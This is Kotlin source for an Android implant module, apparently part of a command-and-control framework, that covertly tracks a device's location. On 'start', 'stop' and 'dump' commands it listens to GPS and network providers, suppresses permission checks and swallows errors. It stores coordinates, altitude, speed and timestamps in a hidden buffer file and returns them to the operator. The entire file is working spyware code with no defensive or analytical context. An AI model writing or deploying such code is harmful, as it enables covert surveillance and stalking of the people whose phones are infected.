package com.c2.implant.modules

import android.annotation.SuppressLint
import android.content.Context
import android.location.Location
import android.location.LocationListener
import android.location.LocationManager
import android.os.Bundle
import android.os.Looper
import com.c2.implant.core.J
import kotlinx.serialization.json.JsonObject
import java.io.File
import java.util.concurrent.ConcurrentLinkedQueue

class LocationContinuousModule : Module {
    override val name = "location_continuous"

    override suspend fun execute(ctx: Context, args: JsonObject): JsonObject {
        return when (J.str(args, "op") ?: "start") {
            "start" -> {
                val interval = J.long(args, "interval_ms") ?: 30000L
                start(ctx, interval)
                J.obj().put("status", "ok").put("op", "start").build()
            }
            "stop" -> {
                stop(ctx)
                J.obj().put("status", "ok").put("op", "stop").build()
            }
            "dump" -> {
                val arr = drain(ctx)
                J.obj().put("status", "ok").put("op", "dump")
                    .putArray("points", arr).build()
            }
            else -> J.obj().put("status", "error")
                .put("error", "unknown_op").build()
        }
    }

    companion object {
        private val buffer = ConcurrentLinkedQueue<JsonObject>()
        @Volatile private var listener: LocationListener? = null
        @Volatile private var lm: LocationManager? = null

        private fun bufferFile(ctx: Context): File =
            File(ctx.filesDir, "location_buffer.jsonl")

        private fun persist(ctx: Context, o: JsonObject) {
            try { bufferFile(ctx).appendText(o.toString() + "\n") }
            catch (_: Throwable) {}
        }

        private fun loadPersisted(ctx: Context) {
            val f = bufferFile(ctx)
            if (!f.exists()) return
            try {
                f.forEachLine { line ->
                    if (line.isNotBlank()) {
                        try { buffer.add(J.parse(line)) } catch (_: Throwable) {}
                    }
                }
                f.writeText("")
            } catch (_: Throwable) {}
        }

        @SuppressLint("MissingPermission")
        @Synchronized
        fun start(ctx: Context, intervalMs: Long) {
            if (listener != null) return
            val manager = ctx.applicationContext
                .getSystemService(Context.LOCATION_SERVICE) as? LocationManager
                ?: return
            lm = manager
            loadPersisted(ctx)
            val l = object : LocationListener {
                override fun onLocationChanged(location: Location) {
                    val o = J.obj()
                        .put("lat", location.latitude)
                        .put("lon", location.longitude)
                        .put("alt", location.altitude)
                        .put("acc", location.accuracy.toDouble())
                        .put("speed", location.speed.toDouble())
                        .put("ts", location.time)
                        .put("provider", location.provider ?: "")
                        .build()
                    buffer.add(o)
                    persist(ctx, o)
                }
                @Deprecated("Deprecated in API 29")
                override fun onStatusChanged(provider: String?, status: Int, extras: Bundle?) {}
                override fun onProviderEnabled(provider: String) {}
                override fun onProviderDisabled(provider: String) {}
            }
            listener = l
            try {
                manager.requestLocationUpdates(
                    LocationManager.GPS_PROVIDER, intervalMs, 0f, l,
                    Looper.getMainLooper())
            } catch (_: Throwable) {}
            try {
                manager.requestLocationUpdates(
                    LocationManager.NETWORK_PROVIDER, intervalMs, 0f, l,
                    Looper.getMainLooper())
            } catch (_: Throwable) {}
        }

        @Synchronized
        fun stop(ctx: Context) {
            val l = listener ?: return
            try { lm?.removeUpdates(l) } catch (_: Throwable) {}
            listener = null
            lm = null
        }

        @Synchronized
        fun drain(ctx: Context): List<kotlinx.serialization.json.JsonElement> {
            loadPersisted(ctx)
            val arr = mutableListOf<kotlinx.serialization.json.JsonElement>()
            while (true) {
                val o = buffer.poll() ?: break
                arr.add(o)
            }
            return arr
        }
    }
}
